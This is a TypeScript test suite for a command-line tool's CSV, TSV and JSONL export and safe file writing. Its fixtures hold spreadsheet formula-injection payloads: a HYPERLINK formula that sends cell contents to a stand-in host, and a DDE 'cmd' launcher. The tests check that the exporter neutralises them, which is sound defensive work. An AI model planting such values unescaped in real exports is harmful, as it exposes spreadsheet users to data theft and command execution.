/** `--format` and `--out`: which rows an answer holds, how each format writes them, and the file they go to. */
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, before, beforeEach, describe, test } from "node:test";
import { fileURLToPath } from "node:url";
import { ExportError, planExport, render, writeExport } from "../src/format.js";

const HOME = mkdtempSync(join(tmpdir(), "aa-format-"));
const OUT = join(HOME, "out");
const ROOT = fileURLToPath(new URL("..", import.meta.url));

/** A csv or tsv reader that keeps to RFC 4180's quoting, to read back what was written. */
function parse(text: string, separator = ","): string[][] {
  const rows: string[][] = [];
  let row: string[] = [];
  let cell = "";
  let quoted = false;
  for (let i = 0; i < text.length; i++) {
    const c = text[i]!;
    if (quoted) {
      if (c !== '"') cell += c;
      else if (text[i + 1] === '"') {
        cell += '"';
        i++;
      } else quoted = false;
    } else if (c === '"') quoted = true;
    else if (c === separator) {
      row.push(cell);
      cell = "";
    } else if (c === "\n") {
      rows.push([...row, cell.replace(/\r$/, "")]);
      row = [];
      cell = "";
    } else cell += c;
  }
  assert.equal(quoted, false, "every quote is closed");
  assert.equal(cell + row.join(""), "", "the last line ends");
  return rows;
}

const HOSTILE: Record<string, unknown>[] = [
  { id: 1, name: 'say "hi", twice', note: "line one\nline two\r\nthree", place: "東京 🗼 \u2028 é" },
  { id: -5, name: '=HYPERLINK("http://x.example/?"&A1,"go")', note: "tab\there", tags: ["a", "b,c"] },
  { id: -1.5e-7, name: "@SUM(A1)", note: null, extra: { deep: "=1+1" } },
  { id: 4, name: "-12.50", note: "+1 415 555 0100", toString: "own" },
];

describe("render", () => {
  test("csv: quotes, commas, newlines and unicode survive a round trip; columns are the union of keys", () => {
    const { text, rows } = render(HOSTILE, "csv");
    assert.equal(rows, 4);
    const [head, ...lines] = parse(text);
    assert.deepEqual(head, ["id", "name", "note", "place", "tags", "extra", "toString"]);
    assert.deepEqual(lines[0], ["1", HOSTILE[0]!.name, HOSTILE[0]!.note, HOSTILE[0]!.place, "", "", ""]);
    assert.ok(text.startsWith("id,name,note,place,tags,extra,toString\r\n"), "lines end in CRLF");
    assert.deepEqual(JSON.parse(lines[1]![4]!), ["a", "b,c"], "a nested value is compact JSON");
    assert.equal(lines[2]![5], '{"deep":"=1+1"}');
    assert.deepEqual([lines[0]![6], lines[3]![6]], ["", "own"], "a key every object inherits is no value");
  });

  test("a text cell that would run as a formula gets an apostrophe; numbers do not", () => {
    for (const format of ["csv", "tsv"] as const) {
      const lines = parse(render(HOSTILE, format).text, format === "csv" ? "," : "\t").slice(1);
      assert.equal(lines[1]![1], `'${HOSTILE[1]!.name}`);
      assert.equal(lines[2]![1], "'@SUM(A1)");
      assert.equal(lines[3]![2], "'+1 415 555 0100");
      assert.deepEqual([lines[1]![0], lines[2]![0]], ["-5", "-1.5e-7"], "a negative number stays a number");
      assert.equal(lines[3]![1], "-12.50", "so does a number the site sends as text");
    }
    const cell = (v: unknown) => parse(render([{ a: v, b: 1 }], "csv").text)[1]![0];
    for (const v of ["\t=1+1", " =1+1", "\n@x", "-", "--1", "-1+cmd|' /C calc'!A0", "＝1+1"])
      assert.equal(cell(v), `'${v}`);
    for (const v of ["-1,234.50", "+.5", "-3e10", " -5", "a=b", "x@y.example", "'=1"]) assert.equal(cell(v), v);
    // a column's name is the site's text too
    assert.deepEqual(parse(render([{ "=1+1": "x", b: 1 }], "csv").text)[0], ["'=1+1", "b"]);
    // a long run of digits is read in linear time
    const t0 = performance.now();
    cell(`-${"1".repeat(400_000)}x`);
    assert.ok(performance.now() - t0 < 2000);
  });

  test("tsv is one LF line per row with the same quoting, and jsonl is exact", () => {
    const tsv = render(HOSTILE, "tsv").text;
    assert.ok(tsv.startsWith("id\tname\tnote\tplace\ttags\textra\ttoString\n"));
    assert.equal(parse(tsv, "\t")[2]![2], "tab\there");
    const lines = render(HOSTILE, "jsonl").text.split("\n");
    assert.equal(lines.pop(), "");
    assert.deepEqual(
      lines.map((l) => JSON.parse(l)),
      JSON.parse(JSON.stringify(HOSTILE)),
    );
  });

  test("--fields sets the columns and their order, a field no row has included", () => {
    const { text } = render([{ b: 1 }, { a: 2, b: 3 }], "csv", ["a", "b", "gone=x.y"]);
    assert.equal(text, "a,b,gone\r\n,1,\r\n2,3,\r\n");
    assert.equal(render([], "csv", ["a", "b"]).text, "a,b\r\n");
    assert.deepEqual(render([], "csv"), { text: "", rows: 0 });
    // a row whose only cell is empty is not a blank line, which readers skip
    assert.equal(render([{ a: null }, { a: 1 }], "csv").text, 'a\r\n""\r\n1\r\n');
  });

  test("the one list inside an answer is its rows; anything unclear is refused, naming --fields and jsonl", () => {
    const inside = { total: 2, page: { items: [{ a: 1 }, { a: 2 }] } };
    assert.deepEqual(render(inside, "csv"), { text: "a\r\n1\r\n2\r\n", rows: 2, list: "page.items" });
    assert.deepEqual(render(inside, "jsonl"), { text: '{"a":1}\n{"a":2}\n', rows: 2, list: "page.items" });
    assert.equal(render({ name: "one", n: 1 }, "csv").text, "name,n\r\none,1\r\n", "one object is one record");
    for (const [data, why] of [
      ["text", /a single string/],
      [7, /a single number/],
      [null, /empty/],
      [undefined, /empty/],
      [[1, 2], /not all objects/],
      [[{ a: 1 }, "x"], /not all objects/],
      [{ a: [{ x: 1 }], b: [{ y: 1 }] }, /more than one list \(a, b\)/],
      [{ name: "x", tags: ["a"] }, /one list \(tags\)/],
      [[{}, {}], /objects are empty/],
    ] as const) {
      assert.throws(
        () => render(data, "csv"),
        (e) => e instanceof ExportError && why.test(e.message) && /--fields.*jsonl/.test(e.next),
      );
      const lines = render(data, "jsonl").text.trimEnd().split("\n");
      assert.deepEqual(
        lines.map((l) => JSON.parse(l)),
        Array.isArray(data) ? data : [data ?? null],
      );
    }
  });
});

describe("planExport and writeExport", () => {
  test("the format is the flag's, else the file's ending's; json without --out is no export", () => {
    const at = (name: string) => join(tmpdir(), name);
    assert.equal(planExport({ out: at("x-none.TSV") }, "call")?.format, "tsv");
    assert.equal(planExport({ out: at("x-none.csv"), format: "jsonl" }, "call")?.format, "jsonl");
    assert.equal(planExport({}, "call"), undefined);
    assert.equal(planExport({ format: "json" }, "result"), undefined);
    assert.throws(() => planExport({ format: "json" }, "call"), /goes with --out/);
    assert.throws(() => planExport({ format: "xml" }, "call"), /csv, tsv, jsonl or json/);
    assert.throws(() => planExport({ out: at("x-none.txt") }, "call"), /does not say the format/);
    assert.throws(() => planExport({ out: join(HOME, "no", "x.csv") }, "call"), /there is no folder/);
    assert.throws(() => planExport({ out: HOME, format: "csv", force: true }, "call"), /is not a file/);
    if (process.platform !== "win32")
      assert.throws(() => planExport({ out: "/dev/null", format: "csv", force: true }, "call"), /is not a file/);
  });

  test("a file made while the call ran is not replaced, and a failed write leaves no temporary file", () => {
    const dir = mkdtempSync(join(HOME, "race-"));
    const path = join(dir, "x.csv");
    const plan = planExport({ out: path }, "call")!;
    writeFileSync(path, "theirs");
    assert.throws(() => writeExport(plan.out!, "ours", plan.force), /exists already/);
    assert.equal(readFileSync(path, "utf8"), "theirs");
    writeExport(path, "ours", true);
    assert.equal(readFileSync(path, "utf8"), "ours");
    assert.deepEqual(readdirSync(dir), ["x.csv"]);
  });
});

describe("the CLI", () => {
  let site: Server;
  let sent: string[] = [];
  const BIG = Array.from({ length: 400 }, (_, i) => ({ id: i, body: "x".repeat(200) }));

  const cli = (...args: string[]) =>
    new Promise<{ code: number; stdout: string; stderr: string }>((done) =>
      execFile(
        process.execPath,
        ["--import", "tsx", join(ROOT, "src", "cli.ts"), ...args],
        { cwd: ROOT, env: { ...process.env, API_ANYTHING_HOME: join(HOME, "home") }, maxBuffer: 64 * 1024 * 1024 },
        (err, stdout, stderr) => done({ code: err ? Number(err.code ?? 1) : 0, stdout, stderr }),
      ),
    );
  const call = (op: string, ...args: string[]) =>
    cli("call", "sheet", op, "--max-tier", "1", "--min-interval", "0", ...args);
  const op = (name: string, response: object = { format: "json" }, more: object = {}) => ({
    name,
    readOnly: true,
    trigger: { url: `${url}/` },
    match: { method: "GET", path: `/${name}` },
    request: { method: "GET", url: `${url}/${name}`, headers: {} },
    params: [],
    slots: [],
    response,
    ...more,
  });
  let url = "";

  before(async () => {
    mkdirSync(OUT);
    site = createServer((req, res) => {
      const path = (req.url ?? "").split("?")[0]!;
      sent.push(`${req.method} ${path}`);
      const bodies: Record<string, unknown> = {
        "/hostile": HOSTILE,
        "/big": BIG,
        "/paged": { items: [{ id: 1 }], next: "p2" },
        "/two": { a: [{ x: 1 }], b: [{ y: 2 }] },
      };
      if (!(path in bodies)) res.writeHead(500, { "content-type": "text/plain" }).end("broken");
      else res.writeHead(200, { "content-type": "application/json" }).end(JSON.stringify(bodies[path]));
    });
    await new Promise<void>((done) => site.listen(0, "127.0.0.1", done));
    url = `http://127.0.0.1:${(site.address() as AddressInfo).port}`;
    mkdirSync(join(HOME, "home", "sites"), { recursive: true });
    writeFileSync(
      join(HOME, "home", "sites", "sheet.json"),
      JSON.stringify({
        name: "sheet",
        baseUrl: url,
        operations: [
          op("hostile"),
          op("big"),
          op(
            "paged",
            { format: "json", extract: "items" },
            {
              params: [{ name: "after", required: false }],
              slots: [{ param: "after", at: ["query:after"] }],
              request: { method: "GET", url: `${url}/paged?after=`, headers: {} },
              paging: { param: "after", next: "next" },
            },
          ),
          op("two"),
          op("down"),
          op(
            "post",
            { format: "json" },
            { readOnly: false, request: { method: "POST", url: `${url}/post`, headers: {} } },
          ),
        ],
      }),
    );
  });
  beforeEach(() => {
    sent = [];
  });
  after(async () => {
    site.closeAllConnections();
    await new Promise((done) => site.close(done));
    rmSync(HOME, { recursive: true, force: true });
  });

  test("--format csv prints the rows alone; --out writes them, 0600, and prints one line of JSON", async () => {
    const shown = await call("hostile", "--format", "csv");
    assert.equal(shown.code, 0, shown.stderr);
    assert.equal(shown.stdout, render(HOSTILE, "csv").text);

    const path = join(OUT, "rows.csv");
    const r = await call("hostile", "--out", path, "--fields", "name,id");
    assert.equal(r.code, 0, r.stderr);
    assert.equal(r.stdout.split("\n").length, 2);
    const text = readFileSync(path, "utf8");
    assert.deepEqual(JSON.parse(r.stdout), {
      ok: true,
      class: "ok",
      path,
      format: "csv",
      rows: 4,
      bytes: Buffer.byteLength(text),
      tier: 1,
    });
    assert.deepEqual(parse(text)[0], ["name", "id"]);
    if (process.platform !== "win32") assert.equal(statSync(path).mode & 0o777, 0o600);
    assert.deepEqual(readdirSync(OUT), ["rows.csv"], "no temporary file is left");
  });

  test("an existing file stops the call before it is sent, unless --force", async () => {
    const path = join(OUT, "kept.jsonl");
    writeFileSync(path, "mine");
    const no = await call("hostile", "--out", path);
    assert.equal(no.code, 1);
    assert.match(JSON.parse(no.stdout).error, /exists already/);
    assert.match(no.stderr, /^next: .*--force/m);
    assert.equal(readFileSync(path, "utf8"), "mine");
    assert.deepEqual(sent, []);

    const target = join(OUT, "linked-to.txt");
    writeFileSync(target, "not mine to change");
    const link = join(OUT, "link.jsonl");
    symlinkSync(target, link);
    assert.equal((await call("hostile", "--out", link)).code, 1, "a link is an existing file");

    for (const p of [path, link]) {
      const yes = await call("hostile", "--out", p, "--force");
      assert.equal(yes.code, 0, yes.stdout);
      assert.equal(readFileSync(p, "utf8"), render(HOSTILE, "jsonl").text);
    }
    assert.equal(readFileSync(target, "utf8"), "not mine to change", "the link is replaced, not what it points at");
  });

  test("a failed call prints its usual JSON and leaves --out alone", async () => {
    const path = join(OUT, "failed.csv");
    const usual = await call("down");
    const r = await call("down", "--out", path);
    const steps = (s: string) => s.split("\n").filter((l) => l.startsWith("next:"));
    assert.deepEqual([r.code, steps(r.stderr)], [usual.code, steps(usual.stderr)]);
    const { ms: _a, ...a } = JSON.parse(r.stdout);
    const { ms: _b, ...b } = JSON.parse(usual.stdout);
    assert.deepEqual(a, b);
    assert.equal(a.ok, false);
    assert.equal(existsSync(path), false);
    writeFileSync(path, "before");
    assert.equal((await call("down", "--out", path, "--force")).code, 1);
    assert.equal(readFileSync(path, "utf8"), "before");
    // without --out the rows are nowhere, and the failure is where it always is
    const piped = await call("down", "--format", "csv");
    assert.equal(JSON.parse(piped.stdout).class, "error");
  });

  test("an answer over the output cap is exported whole, from the call and from the kept answer", async () => {
    const path = join(OUT, "big.csv");
    const r = await call("big", "--out", path, "--max-chars", "300");
    const said = JSON.parse(r.stdout);
    assert.deepEqual([said.rows, said.truncated], [400, undefined], r.stdout);
    assert.equal(parse(readFileSync(path, "utf8")).length, 401);

    const cut = JSON.parse((await call("big", "--max-chars", "300")).stdout);
    assert.ok(cut.resultId && cut.truncated);
    sent = [];
    const lines = await cli("result", cut.resultId, "--format", "jsonl");
    assert.equal(lines.stdout, render(BIG, "jsonl").text);
    const json = join(OUT, "big.json");
    const whole = await cli("result", cut.resultId, "--out", json, "--max-chars", "300");
    assert.equal(JSON.parse(whole.stdout).rows, 400, whole.stdout);
    assert.deepEqual(JSON.parse(readFileSync(json, "utf8")), BIG);
    assert.deepEqual(sent, [], "a kept answer needs no request");

    // --format json alone is the fragment reader it was
    const fragment = JSON.parse((await cli("result", cut.resultId, "--format", "json", "--max-chars", "300")).stdout);
    assert.equal(fragment.encoding, "json");
    assert.equal(fragment.data, JSON.stringify(BIG).slice(0, fragment.data.length));
    const offset = await cli("result", cut.resultId, "--format", "csv", "--offset", "5");
    assert.match(JSON.parse(offset.stdout).error, /--offset/);
    const gone = await cli("result", "00000000-0000-0000-0000-000000000000", "--out", join(OUT, "gone.csv"));
    assert.equal(gone.code, 1);
    assert.equal(existsSync(join(OUT, "gone.csv")), false);
  });

  test("a page of a longer list says so: in the summary, or on stderr beside the rows", async () => {
    const r = JSON.parse((await call("paged", "--out", join(OUT, "paged.tsv"))).stdout);
    assert.deepEqual([r.rows, r.nextPage, r.hasMore], [1, "p2", true]);
    const shown = await call("paged", "--format", "tsv");
    assert.equal(shown.stdout, "id\n1\n");
    assert.match(shown.stderr, /one page.*"p2"/);
  });

  test("rows that are not clear, a write, and flags that are not about rows are refused", async () => {
    const path = join(OUT, "two.csv");
    const two = await call("two", "--out", path);
    assert.equal(two.code, 1);
    assert.match(two.stderr, /^next: .*--fields.*jsonl/m);
    assert.equal(existsSync(path), false);
    const one = await call("two", "--format", "csv", "--fields", "b");
    assert.equal(one.stdout, "y\r\n2\r\n");

    sent = [];
    const write = await call("post", "--allow-writes", "--format", "csv");
    assert.match(JSON.parse(write.stdout).error, /post is a write: nothing was sent/);
    for (const flag of ["--changes", "--changes-only", "--dry"]) {
      const r = await call("hostile", "--format", "csv", flag);
      assert.match(JSON.parse(r.stdout).error, new RegExp(`^${flag} does not go with`));
    }
    assert.deepEqual(sent, []);
  });

  test("with --out, --force replaces the file and still waits out a cool-down", async () => {
    const until = Date.now() + 60_000;
    const { coolDown } = await import("../src/store.js");
    const was = process.env.API_ANYTHING_HOME;
    process.env.API_ANYTHING_HOME = join(HOME, "home");
    try {
      coolDown("sheet", { class: "blocked", reason: "a challenge" }, until - Date.now());
    } finally {
      if (was === undefined) delete process.env.API_ANYTHING_HOME;
      else process.env.API_ANYTHING_HOME = was;
    }
    const held = await call("hostile", "--out", join(OUT, "held.csv"), "--force");
    assert.equal(JSON.parse(held.stdout).cooling, true, held.stdout);
    assert.deepEqual(sent, []);
    assert.equal((await call("hostile", "--format", "csv", "--force")).code, 0);
    assert.equal(sent.length, 1);
  });
});
